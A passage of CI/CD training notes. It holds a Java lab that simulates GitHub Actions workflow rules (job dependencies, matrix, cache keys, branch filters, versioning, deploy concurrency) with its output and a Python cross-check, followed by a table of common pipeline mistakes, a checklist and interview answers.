- **Canary:** send 1–5% of traffic to the new version, compare error rate and latency with the old, then increase step by step (Argo Rollouts, Flagger, a service mesh, or ALB weighted target groups). Catches problems with real traffic while hurting few users.
- **Feature flags:** deploy the code switched off, then turn it on for some users. Separates *deploying* from *releasing*.
- **Database changes:** use **expand and contract**: add the new column (expand), deploy code that writes both, backfill, switch reads, then remove the old column in a later release (contract). Flyway or Liquibase migrations run before the new code needs them and must work with the old code still running.
- **GitOps (Argo CD, Flux):** CI only builds the image and updates a version in a Git repository of manifests; a controller in the cluster pulls and applies it. The cluster's state is whatever Git says, and rollback is `git revert`.
- **Gates:** environment approvals (GitHub), `input` (Jenkins), automated checks (smoke tests, error budget). **Rollback plan:** redeploy the previous image tag (`kubectl rollout undo` or revert the GitOps commit); keep N previous images; practise it.
- **Deploy concurrency:** one deploy per environment at a time, never cancelled half-way. GitHub keeps at most one running and one pending run per group; a newer pending run **replaces** the older pending one (from memory). The lab shows that the deploys of pushes 2 and 3 are dropped and only the newest (push 4) follows push 1, which is right for "deploy the latest", but a problem if every version must pass through staging.

## 11. The lab: workflow runs, matrix, cache keys, branch filters, versions and concurrency
> **In one line:** the rules of Sections 3–10 as code, with the answers you would otherwise learn from a red pipeline.
>
> **Picture:** a flight simulator for pipelines.

```java
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.util.*;

// Dev Essentials Day 4 lab: the rules behind a CI/CD pipeline, as plain Java.
// Job graphs with needs/if and limited runners, matrix expansion, cache keys and restore-keys,
// branch filters, the next version from commit messages, and a deploy concurrency group.
// GitHub Actions / Jenkins rules are from memory of their documentation, simplified; nothing called GitHub or Jenkins.
public class CiLab {
    // ---------- 1. a workflow run: jobs, needs, if, runners ----------
    record Job(String name, int minutes, List<String> needs, String cond) {}   // cond: success | failure | always
    static Map<String, String> status = new LinkedHashMap<>();
    static Map<String, int[]> times = new LinkedHashMap<>();                   // [start, end]
    static List<String> fileOrder = new ArrayList<>();                         // print in the order the jobs are written

    static Set<String> ancestors(Map<String, Job> jobs, String j) {
        Set<String> s = new HashSet<>(); Deque<String> st = new ArrayDeque<>(jobs.get(j).needs());
        while (!st.isEmpty()) { String x = st.pop(); if (s.add(x)) st.addAll(jobs.get(x).needs()); }
        return s;
    }
    // event-driven: when all needs are finished a job is decided; if it runs it waits for a free runner (FIFO by ready time, then file order)
    static void runWorkflow(List<Job> list, int runners, Set<String> failing) {
        Map<String, Job> jobs = new LinkedHashMap<>(); for (Job j : list) jobs.put(j.name(), j);
        status.clear(); times.clear();
        List<String> order = new ArrayList<>(jobs.keySet()); fileOrder = order;
        PriorityQueue<long[]> running = new PriorityQueue<>((a, b) -> a[0] != b[0] ? Long.compare(a[0], b[0]) : Long.compare(a[1], b[1])); // [end, index]
        List<String> queue = new ArrayList<>(); int now = 0, free = runners;
        while (true) {                                                            // (first version looped while status.size() < jobs.size() and lost queued jobs)
            boolean changed = true;
            while (changed) {                                                  // decide every job whose needs are all finished
                changed = false;
                for (String n : order) {
                    if (status.containsKey(n)) continue;
                    Job j = jobs.get(n);
                    if (!j.needs().stream().allMatch(x -> status.containsKey(x) && !status.get(x).equals("running") && !status.get(x).equals("queued"))) continue;
                    boolean run = switch (j.cond()) {
                        case "always" -> true;
                        case "failure" -> ancestors(jobs, n).stream().anyMatch(x -> status.get(x).equals("failure"));
                        default -> j.needs().stream().allMatch(x -> status.get(x).equals("success"));
                    };
                    if (run) { status.put(n, "queued"); queue.add(n); } else { status.put(n, "skipped"); times.put(n, new int[]{now, now}); }
                    changed = true;
                }
            }
            while (free > 0 && !queue.isEmpty()) {
                String n = queue.remove(0); free--; status.put(n, "running");
                times.put(n, new int[]{now, now + jobs.get(n).minutes()}); running.add(new long[]{now + jobs.get(n).minutes(), order.indexOf(n)});
            }
            if (running.isEmpty()) break;
            long[] e = running.poll(); now = (int) e[0]; String n = order.get((int) e[1]); free++;
            status.put(n, failing.contains(n) ? "failure" : "success");
            while (!running.isEmpty() && running.peek()[0] == now) { long[] f = running.poll(); String m = order.get((int) f[1]); free++; status.put(m, failing.contains(m) ? "failure" : "success"); }
        }
    }
    static String summary() {
        StringBuilder sb = new StringBuilder(); int end = 0;
        for (String n : fileOrder) { int[] t = times.get(n); String s = status.get(n); end = Math.max(end, t[1]); sb.append(String.format("  %-14s %-8s %s%n", n, s, s.equals("skipped") ? "" : "min " + t[0] + "-" + t[1])); }
        return sb + "  workflow took " + end + " min";
    }
    static String oneLine() {                                                  // for the dump: name=status@start-end
        StringJoiner sj = new StringJoiner(" "); for (String n : fileOrder) { int[] t = times.get(n); sj.add(n + "=" + status.get(n) + "@" + t[0] + "-" + t[1]); } return sj.toString();
    }

    // ---------- 2. matrix: product, exclude, include (simplified: an include that equals no combination is added) ----------
    static Map<String, String> combo(String... kv) { Map<String, String> m = new LinkedHashMap<>(); for (int i = 0; i < kv.length; i += 2) m.put(kv[i], kv[i + 1]); return m; }
    static List<Map<String, String>> matrix(Map<String, List<String>> axes, List<Map<String, String>> exclude, List<Map<String, String>> include) {
        List<Map<String, String>> out = new ArrayList<>(); out.add(new LinkedHashMap<>());
        for (var ax : axes.entrySet()) {
            List<Map<String, String>> next = new ArrayList<>();
            for (var m : out) for (String v : ax.getValue()) { var c = new LinkedHashMap<>(m); c.put(ax.getKey(), v); next.add(c); }
            out = next;
        }
        out.removeIf(c -> exclude.stream().anyMatch(x -> x.entrySet().stream().allMatch(e -> e.getValue().equals(c.get(e.getKey())))));
        for (var inc : include) if (!out.contains(inc)) out.add(new LinkedHashMap<>(inc));
        return out;
    }

    // ---------- 3. cache: exact key, then each restore-key as a prefix (newest wins); own branch first, then the default branch ----------
    record Entry(String key, String branch, int created) {}
    static String restore(List<Entry> cache, String key, List<String> restoreKeys, String branch, String defaultBranch) {
        List<String> scopes = branch.equals(defaultBranch) ? List.of(branch) : List.of(branch, defaultBranch);
        for (String sc : scopes) for (Entry e : cache) if (e.branch().equals(sc) && e.key().equals(key)) return "hit (exact) " + e.key() + " from " + sc;
        for (String rk : restoreKeys) for (String sc : scopes) {
            Entry best = null;
            for (Entry e : cache) if (e.branch().equals(sc) && e.key().startsWith(rk) && (best == null || e.created() > best.created())) best = e;
            if (best != null) return "partial " + best.key() + " from " + sc + " (save a new entry at the end)";
        }
        return "miss (download everything, save at the end)";
    }
    static String sha256(String s) throws Exception {
        byte[] h = MessageDigest.getInstance("SHA-256").digest(s.getBytes(StandardCharsets.UTF_8));
        return HexFormat.of().formatHex(h).substring(0, 12);
    }

    // ---------- 4. branch filters: * = anything but '/', ** = anything; patterns in order, the last match wins, ! negates ----------
    static String toRegex(String glob) {
        StringBuilder re = new StringBuilder();
        for (int i = 0; i < glob.length(); i++) {
            char c = glob.charAt(i);
            if (c == '*' && i + 1 < glob.length() && glob.charAt(i + 1) == '*') { re.append(".*"); i++; }
            else if (c == '*') re.append("[^/]*");
            else re.append(java.util.regex.Pattern.quote(String.valueOf(c)));
        }
        return re.toString();
    }
    static boolean triggers(List<String> patterns, String branch) {
        boolean on = false;
        for (String p : patterns) {
            boolean neg = p.startsWith("!"); String g = neg ? p.substring(1) : p;
            if (branch.matches(toRegex(g))) on = !neg;
        }
        return on;
    }

    // ---------- 5. next version from Conventional Commits ----------
    static String nextVersion(String last, List<String> commits) {
        int[] v = Arrays.stream(last.split("\\.")).mapToInt(Integer::parseInt).toArray(); int bump = 0;  // 0 none, 1 patch, 2 minor, 3 major
        for (String c : commits) {
            String head = c.contains(":") ? c.substring(0, c.indexOf(':')) : "";
            if (head.endsWith("!") || c.contains("BREAKING CHANGE:")) bump = Math.max(bump, 3);
            else if (head.equals("feat") || head.startsWith("feat(")) bump = Math.max(bump, 2);
            else if (head.equals("fix") || head.startsWith("fix(")) bump = Math.max(bump, 1);
        }
        return switch (bump) { case 3 -> (v[0] + 1) + ".0.0"; case 2 -> v[0] + "." + (v[1] + 1) + ".0"; case 1 -> v[0] + "." + v[1] + "." + (v[2] + 1); default -> last + " (no release)"; };
    }

    // ---------- 6. a concurrency group: one running, at most one pending; a newer pending run cancels the older pending one ----------
    static String concurrency(int[][] pushes, boolean cancelInProgress) {          // pushes: {time, minutes}
        List<String> log = new ArrayList<>(); int runId = -1, runEnd = 0, pending = -1;
        for (int i = 0; i <= pushes.length; i++) {
            int t = i < pushes.length ? pushes[i][0] : Integer.MAX_VALUE;
            while (runId >= 0 && runEnd <= t) {                                // finish the running one, start the pending one
                log.add("run" + (runId + 1) + " done@" + runEnd); int at = runEnd; runId = -1;
                if (pending >= 0) { runId = pending; runEnd = at + pushes[pending][1]; log.add("run" + (pending + 1) + " start@" + at); pending = -1; }
            }
            if (i == pushes.length) break;
            if (runId < 0) { runId = i; runEnd = t + pushes[i][1]; log.add("run" + (i + 1) + " start@" + t); }
            else if (cancelInProgress) { log.add("run" + (runId + 1) + " CANCELLED@" + t); runId = i; runEnd = t + pushes[i][1]; log.add("run" + (i + 1) + " start@" + t); }
            else { if (pending >= 0) log.add("run" + (pending + 1) + " CANCELLED(pending)@" + t); pending = i; }
        }
        return String.join(", ", log);
    }

    static List<Job> pipeline() {
        return List.of(new Job("build", 4, List.of(), "success"), new Job("unit-test", 6, List.of("build"), "success"),
            new Job("it-test", 9, List.of("build"), "success"), new Job("sonar", 3, List.of("build"), "success"),
            new Job("docker", 3, List.of("unit-test", "it-test"), "success"), new Job("deploy-staging", 2, List.of("docker"), "success"),
            new Job("smoke", 2, List.of("deploy-staging"), "success"), new Job("notify-fail", 1, List.of("smoke", "sonar"), "failure"),
            new Job("report", 1, List.of("smoke", "sonar"), "always"));
    }

    public static void main(String[] a) throws Exception {
        if (a.length > 0 && a[0].equals("dump")) { dump(); return; }
        System.out.println("== 1. One workflow run (minutes; unlimited runners vs 2 runners; a failing it-test) ==");
        runWorkflow(pipeline(), 99, Set.of()); System.out.println("all green, unlimited runners:\n" + summary());
        runWorkflow(pipeline(), 2, Set.of()); System.out.println("all green, 2 runners:\n" + summary());
        runWorkflow(pipeline(), 99, Set.of("it-test")); System.out.println("it-test fails, unlimited runners:\n" + summary());

        System.out.println("\n== 2. Matrix ==");
        Map<String, List<String>> axes = new LinkedHashMap<>(); axes.put("os", List.of("ubuntu", "windows")); axes.put("java", List.of("17", "21", "25"));
        var m = matrix(axes, List.of(combo("os", "windows", "java", "17")), List.of(combo("os", "macos", "java", "21")));
        System.out.println(m.size() + " jobs: " + m);

        System.out.println("\n== 3. Maven cache keys ==");
        String pom1 = "<dependency>spring-boot-starter-web 3.5.0</dependency>", pom2 = "<dependency>spring-boot-starter-web 3.5.1</dependency>";
        String k1 = "maven-Linux-" + sha256(pom1), k2 = "maven-Linux-" + sha256(pom2);
        System.out.println("key with pom v1: " + k1 + "\nkey with pom v2: " + k2);
        List<Entry> cache = List.of(new Entry(k1, "main", 10), new Entry("maven-Linux-0a1b2c3d4e5f", "main", 5), new Entry("maven-Linux-ffffeeee0000", "feature/x", 12));
        List<String> rk = List.of("maven-Linux-");
        System.out.println("main, pom v1:        " + restore(cache, k1, rk, "main", "main"));
        System.out.println("feature/y, pom v1:   " + restore(cache, k1, rk, "feature/y", "main"));
        System.out.println("feature/y, pom v2:   " + restore(cache, k2, rk, "feature/y", "main"));
        System.out.println("feature/x, pom v2:   " + restore(cache, k2, rk, "feature/x", "main"));
        System.out.println("feature/y, no restore-keys, pom v2: " + restore(cache, k2, List.of(), "feature/y", "main"));

        System.out.println("\n== 4. Branch filters: [main, release/**, !release/**-alpha, hotfix/*] ==");
        List<String> pats = List.of("main", "release/**", "!release/**-alpha", "hotfix/*");
        for (String b : List.of("main", "main2", "release/2.4", "release/2.4/rc1", "release/2.5-alpha", "hotfix/INC-42", "hotfix/a/b", "feature/login"))
            System.out.printf("  %-18s %s%n", b, triggers(pats, b) ? "runs" : "-");
        System.out.println("  order matters: [!release/**-alpha, release/**] on release/2.5-alpha -> " + (triggers(List.of("!release/**-alpha", "release/**"), "release/2.5-alpha") ? "runs" : "-"));

        System.out.println("\n== 5. Next version (Conventional Commits) ==");
        System.out.println("1.4.2 + [fix: null check, docs: readme]        -> " + nextVersion("1.4.2", List.of("fix: null check", "docs: readme")));
        System.out.println("1.4.2 + [fix(api): 404, feat(order): refunds]  -> " + nextVersion("1.4.2", List.of("fix(api): 404", "feat(order): refunds")));
        System.out.println("1.4.2 + [feat!: drop v1 endpoints]             -> " + nextVersion("1.4.2", List.of("feat!: drop v1 endpoints")));
        System.out.println("1.4.2 + [chore: bump deps, ci: cache]          -> " + nextVersion("1.4.2", List.of("chore: bump deps", "ci: cache")));
        System.out.println("1.9.9 + [refactor: x\\n\\nBREAKING CHANGE: y]     -> " + nextVersion("1.9.9", List.of("refactor: x\n\nBREAKING CHANGE: y")));

        System.out.println("\n== 6. Deploy concurrency group (pushes at minute 0, 2, 3, 4; each deploy takes 5 min) ==");
        int[][] p = {{0, 5}, {2, 5}, {3, 5}, {4, 5}};
        System.out.println("cancel-in-progress: false -> " + concurrency(p, false));
        System.out.println("cancel-in-progress: true  -> " + concurrency(p, true));
    }

    // 3,000 random workflows and 3,000 random branch-filter questions for xcheck.py
    static void dump() {
        Random r = new Random(1404); String[] conds = {"success", "success", "success", "failure", "always"}; StringBuilder sb = new StringBuilder();
        for (int t = 0; t < 3000; t++) {
            int n = 2 + r.nextInt(7), runners = 1 + r.nextInt(3); List<Job> js = new ArrayList<>(); Set<String> fail = new TreeSet<>();
            for (int i = 0; i < n; i++) {
                List<String> needs = new ArrayList<>(); for (int k = 0; k < i; k++) if (r.nextInt(3) == 0) needs.add("j" + k);
                js.add(new Job("j" + i, 1 + r.nextInt(6), needs, i == 0 ? "success" : conds[r.nextInt(conds.length)]));
                if (r.nextInt(5) == 0) fail.add("j" + i);
            }
            runWorkflow(js, runners, fail);
            StringJoiner spec = new StringJoiner(";"); for (Job j : js) spec.add(j.name() + "," + j.minutes() + "," + j.cond() + "," + String.join("+", j.needs()));
            sb.append("WF ").append(runners).append(' ').append(spec).append(' ').append(fail.isEmpty() ? "-" : String.join("+", fail)).append(" | ").append(oneLine()).append('\n');
        }
        String[] parts = {"main", "release", "hotfix", "feature", "2.4", "rc1", "x-alpha", "a"};
        String[] globs = {"main", "release/**", "!release/**-alpha", "hotfix/*", "feature/**", "!feature/a", "*", "**", "release/*", "!**/rc1", "*/a", "!main"};
        for (int t = 0; t < 3000; t++) {
            StringJoiner b = new StringJoiner("/"); int d = 1 + r.nextInt(3); for (int i = 0; i < d; i++) b.add(parts[r.nextInt(parts.length)]);
            List<String> ps = new ArrayList<>(); int k = 1 + r.nextInt(4); for (int i = 0; i < k; i++) ps.add(globs[r.nextInt(globs.length)]);
            sb.append("BR ").append(String.join(",", ps)).append(' ').append(b).append(" | ").append(triggers(ps, b.toString()) ? "runs" : "-").append('\n');
        }
        System.out.print(sb);
    }
}
```

Real output (JDK 21):

```text
== 1. One workflow run (minutes; unlimited runners vs 2 runners; a failing it-test) ==
all green, unlimited runners:
  build          success  min 0-4
  unit-test      success  min 4-10
  it-test        success  min 4-13
  sonar          success  min 4-7
  docker         success  min 13-16
  deploy-staging success  min 16-18
  smoke          success  min 18-20
  notify-fail    skipped  
  report         success  min 20-21
  workflow took 21 min
all green, 2 runners:
  build          success  min 0-4
  unit-test      success  min 4-10
  it-test        success  min 4-13
  sonar          success  min 10-13
  docker         success  min 13-16
  deploy-staging success  min 16-18
  smoke          success  min 18-20
  notify-fail    skipped  
  report         success  min 20-21
  workflow took 21 min
it-test fails, unlimited runners:
  build          success  min 0-4
  unit-test      success  min 4-10
  it-test        failure  min 4-13
  sonar          success  min 4-7
  docker         skipped  
  deploy-staging skipped  
  smoke          skipped  
  notify-fail    success  min 13-14
  report         success  min 13-14
  workflow took 14 min

== 2. Matrix ==
6 jobs: [{os=ubuntu, java=17}, {os=ubuntu, java=21}, {os=ubuntu, java=25}, {os=windows, java=21}, {os=windows, java=25}, {os=macos, java=21}]

== 3. Maven cache keys ==
key with pom v1: maven-Linux-22e9eb6d5734
key with pom v2: maven-Linux-ce3483755557
main, pom v1:        hit (exact) maven-Linux-22e9eb6d5734 from main
feature/y, pom v1:   hit (exact) maven-Linux-22e9eb6d5734 from main
feature/y, pom v2:   partial maven-Linux-22e9eb6d5734 from main (save a new entry at the end)
feature/x, pom v2:   partial maven-Linux-ffffeeee0000 from feature/x (save a new entry at the end)
feature/y, no restore-keys, pom v2: miss (download everything, save at the end)

== 4. Branch filters: [main, release/**, !release/**-alpha, hotfix/*] ==
  main               runs
  main2              -
  release/2.4        runs
  release/2.4/rc1    runs
  release/2.5-alpha  -
  hotfix/INC-42      runs
  hotfix/a/b         -
  feature/login      -
  order matters: [!release/**-alpha, release/**] on release/2.5-alpha -> runs

== 5. Next version (Conventional Commits) ==
1.4.2 + [fix: null check, docs: readme]        -> 1.4.3
1.4.2 + [fix(api): 404, feat(order): refunds]  -> 1.5.0
1.4.2 + [feat!: drop v1 endpoints]             -> 2.0.0
1.4.2 + [chore: bump deps, ci: cache]          -> 1.4.2 (no release)
1.9.9 + [refactor: x\n\nBREAKING CHANGE: y]     -> 2.0.0

== 6. Deploy concurrency group (pushes at minute 0, 2, 3, 4; each deploy takes 5 min) ==
cancel-in-progress: false -> run1 start@0, run2 CANCELLED(pending)@3, run3 CANCELLED(pending)@4, run1 done@5, run4 start@5, run4 done@10
cancel-in-progress: true  -> run1 start@0, run1 CANCELLED@2, run2 start@2, run2 CANCELLED@3, run3 start@3, run3 CANCELLED@4, run4 start@4, run4 done@9
```

**What the run shows:**
- **Part 1:** the dry run of Section 5, line for line: 21 minutes on the critical path; 2 runners delay `sonar` but not the end; a failing `it-test` skips the three jobs after it, runs `notify-fail`, and `report` (`always()`) still runs.
- **Part 2:** 2 OS × 3 Java = 6, minus Windows/Java 17, plus macOS/Java 21 = 6 jobs.
- **Part 3:**
  - On `main` with the same POM, an exact hit.
  - A new branch `feature/y` gets an exact hit **from `main`**, because the default branch's caches are visible to every branch.
  - After a POM change, `restore-keys` restores the old repository from `main` (partial), so only the changed dependencies are downloaded.
  - On `feature/x`, its own (newer) cache wins over `main`'s.
  - With no `restore-keys`, a POM change is a full miss.
- **Part 4:**
  - `main2` doesn't match `main` (patterns match the whole name).
  - `release/2.4/rc1` matches `release/**` but `hotfix/a/b` doesn't match `hotfix/*`, because `*` stops at `/`.
  - `release/2.5-alpha` is excluded by the later `!` pattern, but with the `!` first it runs, because the last match wins.
- **Part 5:** the highest bump wins: fix + feat → minor; `feat!` or a `BREAKING CHANGE:` footer → major; only `chore`/`ci`/`docs` → no release.
- **Part 6:**
  - Without cancelling, pushes 2 and 3 are cancelled while **pending**, and push 4's deploy runs after push 1's.
  - With `cancel-in-progress: true`, every new push kills the running deploy; only push 4 finishes. That is right for CI runs, dangerous for deploys (half-applied changes).

**The independent check** (`java CiLab dump > /tmp/d04dump.txt && python3 xcheck.py /tmp/d04dump.txt`, then the test of the test):

```python
# independent check of CiLab: workflows re-simulated minute by minute (not event by event), ancestors by memoised recursion,
# graphlib proves each graph is acyclic; branch filters with a recursive glob matcher (no regular expressions)
import sys
from graphlib import TopologicalSorter
from functools import lru_cache
def sim(runners, spec, fail):
    jobs = [s.split(',') for s in spec.split(';')]; order = [j[0] for j in jobs]
    J = {n: (int(m), c, [x for x in nd.split('+') if x]) for n, m, c, nd in jobs}
    list(TopologicalSorter({n: J[n][2] for n in order}).static_order())
    @lru_cache(None)
    def anc(n): return frozenset(x for p in J[n][2] for x in anc(p) | {p})
    st, tm, queue, run, t = {}, {}, [], {}, 0
    while len(st) < len(order) or run:
        for n in [n for n, e in run.items() if e == t]: del run[n]; st[n] = 'failure' if n in fail else 'success'
        moved = True
        while moved:
            moved = False
            for n in order:
                if n in st or not all(st.get(p) in ('success', 'failure', 'skipped') for p in J[n][2]): continue
                c = J[n][1]
                go = True if c == 'always' else any(st[a] == 'failure' for a in anc(n)) if c == 'failure' else all(st[p] == 'success' for p in J[n][2])
                if go: st[n] = 'queued'; queue.append(n)
                else: st[n] = 'skipped'; tm[n] = (t, t)
                moved = True
        while queue and len(run) < runners: n = queue.pop(0); st[n] = 'running'; run[n] = t + J[n][0]; tm[n] = (t, t + J[n][0])
        if len(st) == len(order) and not run: break
        t += 1
    return ' '.join(f'{n}={st[n]}@{tm[n][0]}-{tm[n][1]}' for n in order)
def gmatch(p, s):                                   # * = run without '/', ** = any run
    if not p: return not s
    if p.startswith('**'): return any(gmatch(p[2:], s[i:]) for i in range(len(s) + 1))
    if p[0] == '*':
        i = 0
        while True:
            if gmatch(p[1:], s[i:]): return True
            if i == len(s) or s[i] == '/': return False
            i += 1
    return bool(s) and s[0] == p[0] and gmatch(p[1:], s[1:])
def triggers(pats, b):
    on = False
    for p in pats:
        if gmatch(p.lstrip('!'), b): on = not p.startswith('!')
    return on
bad = {'WF': 0, 'BR': 0}; n = {'WF': 0, 'BR': 0}; tally = {}
for line in open(sys.argv[1]):
    kind, rest = line.rstrip('\n').split(' ', 1); n[kind] += 1; q, got = rest.split(' | ')
    if kind == 'WF':
        r, spec, f = q.split(' '); exp = sim(int(r), spec, set(f.split('+')) - {'-'})
        for x in exp.split(): s = x.split('=')[1].split('@')[0]; tally[s] = tally.get(s, 0) + 1
    else:
        pats, b = q.split(' '); exp = 'runs' if triggers(pats.split(','), b) else '-'; tally['BR ' + exp] = tally.get('BR ' + exp, 0) + 1
    bad[kind] += got != exp
print(f"WF: {bad['WF']} of {n['WF']} workflow runs differ (job outcomes: {', '.join(f'{v} {k}' for k, v in sorted(tally.items()) if not k.startswith('BR'))})")
print(f"BR: {bad['BR']} of {n['BR']} branch-filter answers differ ({tally.get('BR runs', 0)} runs, {tally.get('BR -', 0)} not)")

# testtest.py
# test of the test: change 25 workflow lines (one job's end minute +1) and flip 25 branch answers; xcheck.py must report exactly 25 and 25
import random, subprocess, sys
R = random.Random(4); L = open(sys.argv[1]).read().split('\n')[:-1]
wf = [i for i, l in enumerate(L) if l.startswith('WF')]; br = [i for i, l in enumerate(L) if l.startswith('BR')]
for i in R.sample(wf, 25): h, g = L[i].rsplit(' | ', 1); x = g.split(' '); a, e = x[0].rsplit('-', 1); x[0] = f'{a}-{int(e) + 1}'; L[i] = h + ' | ' + ' '.join(x)
for i in R.sample(br, 25): h, g = L[i].rsplit(' | ', 1); L[i] = h + ' | ' + ('-' if g == 'runs' else 'runs')
open('/tmp/d04dump2.txt', 'w').write('\n'.join(L) + '\n')
out = subprocess.run(['python3', 'xcheck.py', '/tmp/d04dump2.txt'], capture_output=True, text=True).stdout.split('\n')
print(out[0].split(' (')[0], '|', out[1].split(' (')[0], '(25 + 25 lines were changed)')
```

Real output:

```text
WF: 0 of 3000 workflow runs differ (job outcomes: 2280 failure, 3887 skipped, 8986 success)
BR: 0 of 3000 branch-filter answers differ (873 runs, 2127 not)
WF: 25 of 3000 workflow runs differ | BR: 25 of 3000 branch-filter answers differ (25 + 25 lines were changed)
```

**The Java built-ins used, explained:**
- **`PriorityQueue<long[]>`** (the running jobs, ordered by end time): a binary heap in an array. `add` puts the item at the end and swaps it up while it is smaller than its parent; `poll` takes the root, moves the last item to the root and swaps it down. Both are **O(log n)**; `peek` is O(1). Space O(n). Simple equivalent: keep a list and find the minimum each time, which is O(n) per `poll`. Its iteration order is **not** sorted; only `poll` gives sorted order.
- **`MessageDigest.getInstance("SHA-256").digest(bytes)`**: runs the SHA-256 compression function over 64-byte blocks, so O(n) time in the input length and O(1) extra space; the result is 32 bytes. Equal inputs give equal hashes, so a key built from it changes exactly when the POM changes. GitHub's `hashFiles` (from memory) is also SHA-256-based but combines the files' hashes in its own way, so the lab's keys are not the keys GitHub would compute.
- **`HexFormat.of().formatHex(bytes)`** (JDK 17+): each byte becomes two hex digits: `HEX[(b >> 4) & 0xF]` and `HEX[b & 0xF]`. O(n).
- **`String.matches(regex)`**: compiles the pattern **every call** (`Pattern.compile(regex).matcher(s).matches()`), then matches the whole string. For hot loops, compile once and keep the `Pattern`. `[^/]*` is how the lab says "any characters except `/`".
- **`String.startsWith(prefix)`**: compares the first `prefix.length()` characters, O(k). Equivalent: `s.length() >= p.length() && s.regionMatches(0, p, 0, p.length())`. That is all a `restore-keys` match is.
- **`LinkedHashMap`**: a `HashMap` plus a doubly linked list through the entries, so iteration follows insertion order (O(1) extra per entry). **`Map.of`** gives an immutable map whose iteration order depends on a per-JVM random salt, which is exactly what broke the first md5 (see the top of this note).
- **`ArrayDeque` as a stack** (the ancestors search): `push`/`pop` at the head, O(1) amortised, no synchronisation; prefer it to the old `Stack` class.

## 12. Common mistakes
| Mistake | What happens | Fix |
|---|---|---|
| Cloud keys stored as repo secrets | A leak gives permanent access; rotation is forgotten | OIDC with a tight `sub` condition |
| `permissions` not set | The token may have broad write rights (depends on repo settings) | `contents: read` at the top, more per job |
| `${{ github.event.* }}` inside `run:` | Script injection from a PR title or branch name | Pass through `env:` and quote `"$VAR"` |
| `pull_request_target` + checkout of the PR head | Fork code runs with secrets | Use `pull_request`; if you must, never run PR code there |
| Rebuilding the image for production | Production runs something never tested | Build once, tag with the SHA, promote |
| Tagging only `latest` | Can't tell what runs, can't roll back reliably | Tag with the SHA (and SemVer); deploy by tag or digest |
| No `fetch-depth: 0` in release jobs | `git describe` fails, versions are wrong | Fetch full history for release jobs |
| A `!` branch pattern before the positive one | The exclusion does nothing | Positive first, `!` after (the last match wins) |
| Matrix versions as numbers (`3.10`) | YAML turns them into `3.1` | Quote them |
| `cancel-in-progress: true` on deploys | Half-applied deployments | `false` for deploys; `true` only for CI runs |
| Cache key without the lock-file hash | A stale cache is restored forever | Hash `pom.xml` / `gradle.lockfile`; add `restore-keys` |
| Retrying flaky tests forever | Real bugs hidden; the suite rots | Quarantine, track, fix; retry at most once with a report |
| One giant job | Slow feedback; one failure hides others | Split jobs; run fast checks first |
| Jenkins `sh "… $PASSWORD …"` with double quotes | The secret is interpolated by Groovy and can leak | Single quotes, let the shell expand it |
| Holding a Jenkins agent during `input` | Agents blocked for hours | `input` outside the agent / with `agent none` |
| `if: always()` on a deploy | Deploys even after failed tests | Default `success()`; `always()` only for reports and clean-up |

## 13. Every-corner checklist
- [ ] Triggers: push to `main`/`release/**`, PRs to `main`, manual dispatch; `paths` filters for monorepos; cron times in UTC.
- [ ] Top-level `permissions: contents: read`; `id-token: write` only where OIDC is used; secrets only in the jobs and environments that need them.
- [ ] Actions pinned (SHA for third-party), Dependabot on; `CODEOWNERS` on `.github/`.
- [ ] Fast job first (compile + unit tests); integration tests (Testcontainers) in their own job; Sonar/dependency/secret scans.
- [ ] Cache keyed by the lock-file hash with `restore-keys`; warmed on `main`.
- [ ] Test reports published even on failure (`if: ${{ !cancelled() }}` / `post { always }`).
- [ ] One image per commit, tagged with the SHA, scanned, optionally signed; promoted unchanged.
- [ ] Deploy jobs: `environment` with approvals for production, `concurrency` per environment with no cancel, `timeout-minutes`.
- [ ] Release jobs: `fetch-depth: 0`, version from tags/Conventional Commits, version and SHA visible in `/actuator/info`.
- [ ] Rollback documented and practised; database migrations backward-compatible (expand and contract).
- [ ] Branch protection: required checks and reviews, no force-push to `main`.
- [ ] Jenkins: thin `Jenkinsfile`, shared library, `timeout`, `disableConcurrentBuilds`, credentials via `withCredentials` with single-quoted `sh`, agents ephemeral where possible.

## 14. Interview questions with answers
1. **CI vs continuous delivery vs continuous deployment?** CI: every change is merged often and built and tested automatically. Delivery: every green build is releasable, a person presses the button. Deployment: every green build goes to production automatically. Most teams I know do CI plus delivery with an approval for production.
2. **Walk me through your pipeline.** Use Section 2: PR checks (compile, unit, integration with Testcontainers, Sonar, scans) under 10 minutes and required for merge; on `main`, one image tagged with the SHA, pushed to ECR with OIDC credentials; deploy to staging, smoke tests, approval, rolling or canary to production; metrics watched; rollback by redeploying the previous tag.
3. **How do you keep secrets safe in CI?** No long-lived cloud keys (OIDC); secrets scoped to environments and jobs; least-privilege `GITHUB_TOKEN`; no secrets for fork PRs; untrusted input via `env:`; secret scanning on pushes; rotate anything that leaks.
4. **The build takes 25 minutes. How do you speed it up?** Measure first (which job and step). Then: cache dependencies by lock-file hash, run independent jobs in parallel and shorten the critical path, split slow integration tests or shard them, `paths` filters, avoid rebuilding (artifacts), bigger runners for the heavy job, Maven `-T`, and cut the test pyramid's top (fewer slow end-to-end tests).
5. **What is the difference between an artifact and a cache?** An artifact is an output of this run (the JAR, reports), passed between jobs or kept; a cache is reused input across runs (dependencies) that only changes speed.
6. **What happens to jobs after a failed job?** By default they're skipped, because `if` implicitly includes `success()`; and a skipped job skips its dependants too. Use `failure()` for notifications and `!cancelled()` for reports.
7. **How do branch filters work?** `*` matches within one path segment, `**` across `/`, `!` excludes, and the last matching pattern wins.
8. **Jenkins vs GitHub Actions?** Section 8's table; the honest answer depends on hosting needs (on-prem network, compliance) and who maintains the server.
9. **How do you roll back?** Redeploy the previous image tag (or `git revert` in GitOps); possible only if the image was kept and the database change is backward-compatible. Canary plus automatic analysis rolls back before most users see a problem.
10. **How do you handle flaky tests?** Detect (rerun and compare, track failure rates), quarantine them out of the required checks with a ticket, fix the cause (time, order, shared state, async waits: use Awaitility, not `sleep`), and limit automatic retries to one with visibility.
11. **What is OIDC in CI, and why is it better than keys?** Section 7: GitHub signs a short token describing the workflow; the cloud trusts that issuer for a specific repo and branch and returns credentials valid for about an hour. Nothing long-lived is stored, and access is tied to *which* workflow is running.
12. **How do you version builds?** SemVer tags for releases, the next version from Conventional Commits, `git describe` (tag + count + SHA) for snapshots, images tagged with the SHA, and the version exposed by the app.
13. **Blue/green vs canary?** Blue/green switches all traffic at once with an instant switch back, at double capacity; canary moves a small share first and compares metrics, catching problems with less blast radius but needing traffic splitting and good metrics.
